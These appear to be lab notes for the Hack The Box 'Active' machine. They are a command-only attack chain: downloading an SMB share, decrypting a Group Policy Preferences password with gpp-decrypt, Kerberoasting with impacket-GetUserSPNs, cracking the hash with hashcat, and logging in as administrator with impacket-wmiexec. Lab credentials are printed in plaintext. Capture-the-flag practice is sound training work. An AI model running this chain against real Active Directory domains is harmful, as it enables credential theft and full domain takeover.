smb: \> cd active.htb
smb: \active.htb\> recurse ON
smb: \active.htb\> prompt OFF
smb: \active.htb\> mget *

![[Screenshot 2025-11-09 at 3.52.29 PM.png]]
┌──(prim30p㉿kali)-[~/Desktop/active.htb]
└─$ gpp-decrypt edBSHOwhZLTjt/QS9FeIcJ83mjWA98gw9guKOhJOdcqh+ZGMeXOsQbCpZ3xUjTLfCuNH8pG5aSVYdYw/NglVmQ

GPPstillStandingStrong2k18

└─$ impacket-GetUserSPNs active.htb/svc_tgs -dc-ip 10.129.141.166
└─$ impacket-GetUserSPNs active.htb/svc_tgs -dc-ip 10.129.141.166 -request
└─$ hashcat -m 13100 hash1.txt /usr/share/wordlists/rockyou.txt   
└─$ impacket-wmiexec active.htb/administrator:Ticketmaster1968@10.129.141.166
